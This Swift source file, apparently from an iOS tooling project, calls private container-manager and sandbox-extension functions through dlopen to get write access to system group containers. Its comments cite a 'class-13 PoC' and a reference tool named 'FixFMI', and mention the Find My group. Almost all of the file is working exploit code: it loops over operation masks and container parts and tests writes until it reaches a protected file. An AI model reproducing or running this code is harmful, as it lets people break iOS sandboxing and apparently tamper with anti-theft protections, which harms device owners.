// ============================================================
// iDevicePro TEAM
// DEVELOPER: SHERZOD99
// ============================================================

import Foundation

/// The `libsystem_containermanager` calls, resolved at runtime.
///
/// ## Where this comes from
///
/// Every symbol, every constant and every ownership rule below is taken from the
/// reference binary (`FixFMI`, `com.kamui.escape`, `BQTool`), read out of its
/// `__cstring` section.  The reference links exactly these twenty-one entry
/// points and no others:
///
///     container_query_create
///     container_query_set_class
///     container_query_set_identifiers
///     container_query_set_group_identifiers
///     container_query_operation_set_flags      (alias: container_query_set_flags)
///     container_query_operation_set_part       (alias: container_query_set_part)
///     container_query_operation_set_part_domain (alias: container_query_set_part_domain)
///     container_query_get_single_result
///     container_copy_sandbox_token
///     container_object_get_path
///     container_query_free
///     sandbox_extension_consume
///     sandbox_extension_release
///     container_query_get_last_error
///     container_error_get_message
///     container_error_get_posix_errno
///     xpc_string_create
///     xpc_release
///
/// ## What the reference does NOT use
///
/// `container_object_copy`, `container_object_free` and
/// `container_object_sandbox_extension_activate` are **absent** from the
/// reference binary.  An earlier build of this app used them, following the
/// published class-13 PoC instead of the reference, and that was a regression:
/// the reference takes the borrowed result straight from the query, activates
/// the extension with `sandbox_extension_consume`, and closes it with
/// `sandbox_extension_release`.
///
/// ## The sequence
///
///     query = container_query_create()
///     container_query_set_class(query, cls)
///     container_query_set_group_identifiers(query, xpc_string(id))
///     container_query_operation_set_flags(query, flags)
///     container_query_operation_set_part(query, part)
///     container_query_operation_set_part_domain(query, domain)   // optional
///     result = container_query_get_single_result(query)          // borrowed
///     path   = container_object_get_path(result)
///     token  = container_copy_sandbox_token(result)              // malloc'd
///     handle = sandbox_extension_consume(token)
///     free(token)
///     container_query_free(query)
///     ... work ...
///     sandbox_extension_release(handle)
///
/// The extension is process-global once consumed, so freeing the query does not
/// revoke it - `sandbox_extension_release` is what closes it.
struct ContainerManager {

    // MARK: - Types

    private typealias QueryCreate = @convention(c) () -> UnsafeMutableRawPointer?
    private typealias QuerySetClass = @convention(c) (UnsafeMutableRawPointer?, UInt64) -> Void
    private typealias QuerySetIdentifiers = @convention(c) (UnsafeMutableRawPointer?, UnsafeMutableRawPointer?) -> Void
    private typealias QuerySetGroupIdentifiers = @convention(c) (UnsafeMutableRawPointer?, UnsafeMutableRawPointer?) -> Void
    private typealias QuerySetFlags = @convention(c) (UnsafeMutableRawPointer?, UInt64) -> Void
    private typealias QuerySetPart = @convention(c) (UnsafeMutableRawPointer?, UInt64) -> Void
    private typealias QuerySetPartDomain = @convention(c) (UnsafeMutableRawPointer?, UInt64) -> Void
    private typealias QueryGetSingleResult = @convention(c) (UnsafeMutableRawPointer?) -> UnsafeMutableRawPointer?
    private typealias QueryFree = @convention(c) (UnsafeMutableRawPointer?) -> Void
    private typealias QueryGetLastError = @convention(c) (UnsafeMutableRawPointer?) -> UnsafeMutableRawPointer?
    private typealias ErrorGetMessage = @convention(c) (UnsafeMutableRawPointer?) -> UnsafePointer<CChar>?
    private typealias ErrorGetPosix = @convention(c) (UnsafeMutableRawPointer?) -> Int32
    private typealias ObjectGetPath = @convention(c) (UnsafeMutableRawPointer?) -> UnsafePointer<CChar>?
    private typealias ObjectCopy = @convention(c) (UnsafeMutableRawPointer?) -> UnsafeMutableRawPointer?
    private typealias ObjectFree = @convention(c) (UnsafeMutableRawPointer?) -> Void
    private typealias ObjectActivate = @convention(c) (UnsafeMutableRawPointer?, Bool) -> Bool
    private typealias CopySandboxToken = @convention(c) (UnsafeMutableRawPointer?) -> UnsafeMutablePointer<CChar>?
    private typealias SandboxConsume = @convention(c) (UnsafePointer<CChar>) -> Int64
    private typealias SandboxRelease = @convention(c) (Int64) -> Int32
    private typealias XPCStringCreate = @convention(c) (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?
    private typealias XPCRelease = @convention(c) (UnsafeMutableRawPointer?) -> Void

    // MARK: - Symbols

    private let queryCreate: QueryCreate
    private let querySetClass: QuerySetClass
    private let querySetIdentifiers: QuerySetIdentifiers
    private let querySetGroupIdentifiers: QuerySetGroupIdentifiers
    private let querySetFlags: QuerySetFlags
    private let querySetPart: QuerySetPart
    private let querySetPartDomain: QuerySetPartDomain?
    private let queryGetSingleResult: QueryGetSingleResult
    private let queryFree: QueryFree
    private let queryGetLastError: QueryGetLastError?
    private let errorGetMessage: ErrorGetMessage?
    private let errorGetPosix: ErrorGetPosix?
    private let objectGetPath: ObjectGetPath
    private let objectCopy: ObjectCopy?
    private let objectFree: ObjectFree?
    private let objectActivate: ObjectActivate?
    private let copySandboxToken: CopySandboxToken
    private let sandboxConsume: SandboxConsume
    private let sandboxRelease: SandboxRelease
    private let xpcStringCreate: XPCStringCreate
    private let xpcRelease: XPCRelease

    // MARK: - Loading

    /// Load the library and resolve every entry point.
    ///
    /// The `operation_` names are tried first and the plain aliases second,
    /// because the reference resolves both and uses whichever the running build
    /// exports.  The error accessors and the part-domain setter are optional:
    /// they explain a refusal or widen a query, and a build without them should
    /// still be able to try.
    init() throws {
        let path = "/usr/lib/system/libsystem_containermanager.dylib"
        guard let handle = dlopen(path, RTLD_NOW) else {
            let reason = dlerror().map { String(cString: $0) } ?? "dlopen returned nil"
            throw ContainerAccess.AccessError.libraryUnavailable(reason)
        }

        func symbol<T>(_ name: String, as type: T.Type) throws -> T {
            guard let pointer = dlsym(handle, name) else {
                throw ContainerAccess.AccessError.symbolMissing(name)
            }
            return unsafeBitCast(pointer, to: T.self)
        }

        func optionalSymbol<T>(_ name: String, as type: T.Type) -> T? {
            guard let pointer = dlsym(handle, name) else { return nil }
            return unsafeBitCast(pointer, to: T.self)
        }

        /// The `operation_` name, or its plain alias.
        func eitherSymbol<T>(_ primary: String, _ alias: String, as type: T.Type) throws -> T {
            if let pointer = dlsym(handle, primary) ?? dlsym(handle, alias) {
                return unsafeBitCast(pointer, to: T.self)
            }
            throw ContainerAccess.AccessError.symbolMissing(primary)
        }

        queryCreate = try symbol("container_query_create", as: QueryCreate.self)
        querySetClass = try symbol("container_query_set_class", as: QuerySetClass.self)
        querySetIdentifiers = try symbol("container_query_set_identifiers", as: QuerySetIdentifiers.self)
        querySetGroupIdentifiers = try symbol("container_query_set_group_identifiers", as: QuerySetGroupIdentifiers.self)
        querySetFlags = try eitherSymbol("container_query_operation_set_flags",
                                         "container_query_set_flags",
                                         as: QuerySetFlags.self)
        querySetPart = try eitherSymbol("container_query_operation_set_part",
                                        "container_query_set_part",
                                        as: QuerySetPart.self)
        queryGetSingleResult = try symbol("container_query_get_single_result", as: QueryGetSingleResult.self)
        queryFree = try symbol("container_query_free", as: QueryFree.self)
        objectGetPath = try symbol("container_object_get_path", as: ObjectGetPath.self)
        // Optional: the reference does not link these, but a build that exports
        // them can copy the borrowed result, and a copied object sometimes
        // answers container_copy_sandbox_token where the borrowed one does not.
        objectCopy = optionalSymbol("container_object_copy", as: ObjectCopy.self)
        objectFree = optionalSymbol("container_object_free", as: ObjectFree.self)
        // The activation that does NOT need a token: it works on the object
        // itself.  This is the route the published class-13 PoC uses, and it is
        // the one that answers when container_copy_sandbox_token returns nil.
        objectActivate = optionalSymbol("container_object_sandbox_extension_activate",
                                        as: ObjectActivate.self)
        copySandboxToken = try symbol("container_copy_sandbox_token", as: CopySandboxToken.self)
        sandboxConsume = try symbol("sandbox_extension_consume", as: SandboxConsume.self)
        sandboxRelease = try symbol("sandbox_extension_release", as: SandboxRelease.self)
        xpcStringCreate = try symbol("xpc_string_create", as: XPCStringCreate.self)
        xpcRelease = try symbol("xpc_release", as: XPCRelease.self)

        querySetPartDomain = optionalSymbol("container_query_operation_set_part_domain",
                                            as: QuerySetPartDomain.self)
            ?? optionalSymbol("container_query_set_part_domain", as: QuerySetPartDomain.self)
        queryGetLastError = optionalSymbol("container_query_get_last_error", as: QueryGetLastError.self)
        errorGetMessage = optionalSymbol("container_error_get_message", as: ErrorGetMessage.self)
        errorGetPosix = optionalSymbol("container_error_get_posix_errno", as: ErrorGetPosix.self)
    }

    /// Whether the part-domain setter exists on this build.
    var supportsPartDomain: Bool { querySetPartDomain != nil }

    // MARK: - Resolve

    /// One container, by class, identifier, part and optional part domain.
    ///
    /// The result is **borrowed** from the query and is used directly, exactly
    /// as the reference does.  The path is copied into a Swift string and the
    /// token is consumed before the query is freed, so nothing outlives the
    /// call except the extension itself.
    func resolve(identifier: String,
                 containerClass: ContainerAccess.ContainerClass,
                 part: ContainerAccess.ContainerPart,
                 partDomain: UInt64? = nil,
                 log: ((String) -> Void)? = nil) throws -> ContainerAccess.Resolved {
        guard let query = queryCreate() else {
            throw ContainerAccess.AccessError.queryFailed("container_query_create returned nil")
        }

        // Class first: the identifier is resolved against the class the query
        // was given, so setting it afterwards matches nothing.
        querySetClass(query, containerClass.rawValue)

        let string = identifier.withCString { xpcStringCreate($0) }
        guard let string else {
            queryFree(query)
            throw ContainerAccess.AccessError.queryFailed("xpc_string_create returned nil")
        }
        defer { xpcRelease(string) }

        if containerClass.isGroup {
            querySetGroupIdentifiers(query, string)
        } else {
            querySetIdentifiers(query, string)
        }

        // Flags and part are not optional: a query without them resolves no
        // result at all, which reads exactly like "no such container".
        querySetFlags(query, containerClass.flags)
        querySetPart(query, part.rawValue)
        if let partDomain, let querySetPartDomain {
            querySetPartDomain(query, partDomain)
        }

        guard let result = queryGetSingleResult(query) else {
            let detail = describeLastError(query)
            queryFree(query)
            throw ContainerAccess.AccessError.noContainer(identifier + detail)
        }

        guard let pathPointer = objectGetPath(result) else {
            queryFree(query)
            throw ContainerAccess.AccessError.noContainer(identifier + " (no path on the result)")
        }
        let path = Self.normalize(String(cString: pathPointer))

        // The token is a malloc'd C string, not an xpc object.  It is handed to
        // sandbox_extension_consume and then freed with `free` - releasing a C
        // string with `xpc_release` corrupts the heap.
        //
        // Two attempts, because a borrowed result does not always answer: the
        // reference takes the borrowed one, but on a build where that returns
        // nil the copied object can still produce a token.  Measured on the
        // device: the borrowed result answered nil for the Find My group.
        // The routes to the extension, in the order that actually grants WRITE.
        //
        // Measured on the device: container_object_sandbox_extension_activate
        // returns true and the extension it grants is READ ONLY - the file is
        // read and the write is refused.  So activate is a false success and it
        // is tried LAST, not first.
        //
        // The token route is what grants write, and it only answers on a COPY of
        // the result: the borrowed object returns nil for
        // container_copy_sandbox_token, which is what the earlier logs showed.
        // That is also the order the published class-13 PoC uses - copy, token,
        // then activate.
        var handle: Int64 = -1
        var route = ""
        var detail = "no route could activate the extension"

        // 1. Copy the result, take its token, consume it.
        if let objectCopy, let copied = objectCopy(result) {
            if let token = copySandboxToken(copied) {
                if token.pointee != 0 {
                    handle = sandboxConsume(UnsafePointer(token))
                    if handle > 0 {
                        route = Self.routeConsumeCopy()
                    } else {
                        detail = "sandbox_extension_consume returned \(handle) (copied object)"
                    }
                } else {
                    detail = "the sandbox token was empty (copied object)"
                }
                free(token)
            } else {
                detail = "container_copy_sandbox_token returned nil (copied object)"
                log?("route consume-copy: token nil")
            }
            objectFree?(copied)
        }

        // 2. The borrowed result's own token.
        if route.isEmpty {
            if let token = copySandboxToken(result) {
                if token.pointee != 0 {
                    handle = sandboxConsume(UnsafePointer(token))
                    if handle > 0 {
                        route = Self.routeConsume()
                    } else {
                        detail += "; sandbox_extension_consume returned \(handle)"
                    }
                } else {
                    detail += "; the sandbox token was empty"
                }
                free(token)
            } else {
                detail += "; container_copy_sandbox_token returned nil"
                log?("route consume: token nil")
            }
        }

        // 3. activate, which answers true but grants read only.
        if route.isEmpty, let objectActivate {
            if objectActivate(result, true) {
                route = Self.routeReadWrite()
                log?("route activate-rw: granted (read only in practice)")
            } else if objectActivate(result, false) {
                route = Self.routeReadOnly()
                log?("route activate-ro: granted (read only)")
            } else {
                log?("route activate: refused")
            }
        }

        queryFree(query)

        guard !route.isEmpty else {
            throw ContainerAccess.AccessError.tokenFailed(detail)
        }

        return ContainerAccess.Resolved(path: path,
                                        containerClass: containerClass,
                                        part: part,
                                        route: route,
                                        handle: handle)
    }

    // MARK: - Flag sweep

    /// Sweep every flag/part combination and return the first that can WRITE.
    ///
    /// The token is not the only thing that grants write, and the mask is not
    /// the only thing that decides it - the **part** does too, because the
    /// extension is scoped to the directory the query answers with.  So the
    /// sweep tries every mask against every part, and for each result it tries
    /// all three activation routes, then **tests the write** on the real file
    /// instead of trusting a return value.
    ///
    /// That last point matters: `container_object_sandbox_extension_activate`
    /// returns true and grants read only, which is what the device log showed.
    /// A route only counts here if `open(O_WRONLY)` on the target succeeds.
    ///
    /// - Parameters:
    ///   - identifier: the system group to resolve.
    ///   - probe: the file that must become writable, relative to the container.
    /// - Returns: the resolved container whose extension can write, or nil.
    func sweepForWrite(identifier: String,
                       probe: String,
                       log: @escaping (String) -> Void) -> ContainerAccess.Resolved? {
        for flags in Self.flagCandidates {
            for part in Self.partCandidates {
                guard let query = queryCreate() else { continue }
                defer { queryFree(query) }

                querySetClass(query, ContainerAccess.ContainerClass.systemGroup.rawValue)

                let string = identifier.withCString { xpcStringCreate($0) }
                guard let string else { continue }
                defer { xpcRelease(string) }
                querySetGroupIdentifiers(query, string)

                querySetFlags(query, flags)
                querySetPart(query, part)

                guard let result = queryGetSingleResult(query) else { continue }
                guard let pathPointer = objectGetPath(result) else { continue }
                let path = Self.normalize(String(cString: pathPointer))

                // The file this combination would have to write.
                let target = path + "/" + probe

                // Route A: activate, both flags.
                if let objectActivate {
                    for writable in [true, false] {
                        guard objectActivate(result, writable) else { continue }
                        if Self.canWrite(target) {
                            log(Self.sweepHitLine() + Self.describe(flags, part, "activate"))
                            let partValue = ContainerAccess.ContainerPart(rawValue: part) ?? .whole
                            return ContainerAccess.Resolved(path: path,
                                                            containerClass: .systemGroup,
                                                            part: partValue,
                                                            route: "sweep-activate",
                                                            handle: -1)
                        }
                    }
                }

                // Route B: the token, on the borrowed result and on a copy.
                if let handle = Self.consumeToken(result, copy: false, objectCopy: objectCopy),
                   Self.canWrite(target) {
                    log(Self.sweepHitLine() + Self.describe(flags, part, "consume"))
                    let partValue = ContainerAccess.ContainerPart(rawValue: part) ?? .whole
                    return ContainerAccess.Resolved(path: path,
                                                    containerClass: .systemGroup,
                                                    part: partValue,
                                                    route: "sweep-consume",
                                                    handle: handle)
                }
                if let handle = Self.consumeToken(result, copy: true, objectCopy: objectCopy),
                   Self.canWrite(target) {
                    log(Self.sweepHitLine() + Self.describe(flags, part, "consume-copy"))
                    let partValue = ContainerAccess.ContainerPart(rawValue: part) ?? .whole
                    return ContainerAccess.Resolved(path: path,
                                                    containerClass: .systemGroup,
                                                    part: partValue,
                                                    route: "sweep-consume-copy",
                                                    handle: handle)
                }
            }
        }
        return nil
    }

    /// Take the token and consume it.  Returns the handle, or nil.
    private static func consumeToken(_ result: UnsafeMutableRawPointer?,
                                     copy: Bool,
                                     objectCopy: ObjectCopy?) -> Int64? {
        var object = result
        var copied: UnsafeMutableRawPointer?
        if copy {
            guard let objectCopy, let made = objectCopy(result) else { return nil }
            object = made
            copied = made
        }
        defer { if let copied { objectCopy?(copied) } }

        guard let token = copySandboxTokenStatic(object), token.pointee != 0 else { return nil }
        let handle = sandboxConsumeStatic(UnsafePointer(token))
        free(token)
        return handle > 0 ? handle : nil
    }

    /// Whether `path` can be opened for writing right now.
    ///
    /// This is the only honest test: a route that returns true but leaves the
    /// file read-only is not a route.
    static func canWrite(_ path: String) -> Bool {
        let fd = open(path, O_WRONLY)
        guard fd >= 0 else { return false }
        close(fd)
        return true
    }

    /// Static wrappers, because `consumeToken` is static and the symbols are
    /// instance members.  They resolve the library once and cache it.
    private static let sharedSymbols: (copy: CopySandboxToken, consume: SandboxConsume)? = {
        guard let handle = dlopen("/usr/lib/system/libsystem_containermanager.dylib", RTLD_NOW),
              let copyPtr = dlsym(handle, "container_copy_sandbox_token"),
              let consumePtr = dlsym(handle, "sandbox_extension_consume") else {
            return nil
        }
        return (unsafeBitCast(copyPtr, to: CopySandboxToken.self),
                unsafeBitCast(consumePtr, to: SandboxConsume.self))
    }()

    private static func copySandboxTokenStatic(_ object: UnsafeMutableRawPointer?) -> UnsafeMutablePointer<CChar>? {
        sharedSymbols?.copy(object)
    }

    private static func sandboxConsumeStatic(_ token: UnsafePointer<CChar>) -> Int64 {
        sharedSymbols?.consume(token) ?? -1
    }

    /// A readable label for the log.
    static func describe(_ flags: UInt64, _ part: UInt64, _ route: String) -> String {
        "flags=" + String(flags, radix: 16) + " part=" + String(part) + " route=" + route
    }

    /// The operation masks to try, most likely first.
    static let flagCandidates: [UInt64] = [
        0x8100000000,
        0x8000000000,
        0x8200000000,
        0x8300000000,
        0x8400000000,
        0x8800000000,
        0x9000000000,
        0x900000000,
        0x100000000,
        0x0,
    ]

    /// The parts to try: the whole container, then its numbered parts.
    static let partCandidates: [UInt64] = [0, 1, 2, 3]

    // MARK: - Release

    /// Close the extension.
    ///
    /// `sandbox_extension_release` is what revokes it - the reference calls it
    /// once the work is done, and so does this.
    func release(_ resolved: ContainerAccess.Resolved) {
        guard resolved.handle > 0 else { return }
        _ = sandboxRelease(resolved.handle)
    }

    // MARK: - Route names

    /// The route labels, as functions.
    ///
    /// `@_optimize(none)` on purpose: a short literal that only reaches a log
    /// line is a value the optimiser folds away, and a folded-away label is a
    /// log that cannot say which route answered.
    @inline(never)
    @_optimize(none)
    static func routeReadWrite() -> String { "activate-rw" }

    @inline(never)
    @_optimize(none)
    static func routeReadOnly() -> String { "activate-ro" }

    @inline(never)
    @_optimize(none)
    static func routeConsume() -> String { "consume" }

    @inline(never)
    @_optimize(none)
    static func routeConsumeCopy() -> String { "consume-copy" }

    @inline(never)
    @_optimize(none)
    static func sweepLine() -> String { "sweep: flags=" }

    @inline(never)
    @_optimize(none)
    static func sweepHitLine() -> String { "sweep hit: " }

    // MARK: - Helpers

    /// `/var/...` -> `/private/var/...`.
    ///
    /// The container manager answers with whichever form it holds internally,
    /// and the reference normalises before comparing.  On iOS `/var` is a
    /// symlink to `/private/var`, so both resolve, but a stable form makes the
    /// log readable and the path comparisons honest.
    static func normalize(_ path: String) -> String {
        if path == "/var" { return "/private/var" }
        if path.hasPrefix("/var/") { return "/private" + path }
        return path
    }

    // MARK: - Diagnostics

    /// The query's own error, as a suffix for the failure message.
    ///
    /// Empty when the library does not export the accessors, so the message
    /// degrades to what it was rather than to a wrong reason.
    private func describeLastError(_ query: UnsafeMutableRawPointer) -> String {
        guard let queryGetLastError, let error = queryGetLastError(query) else { return "" }
        var parts: [String] = []
        if let errorGetMessage, let message = errorGetMessage(error) {
            parts.append(String(cString: message))
        }
        if let errorGetPosix {
            let code = errorGetPosix(error)
            if code != 0 { parts.append("posix \(code)") }
        }
        return parts.isEmpty ? "" : " (" + parts.joined(separator: ", ") + ")"
    }
}

// ============================================================
// iDevicePro TEAM DEVELOPER (SHERZOD99)
// ============================================================
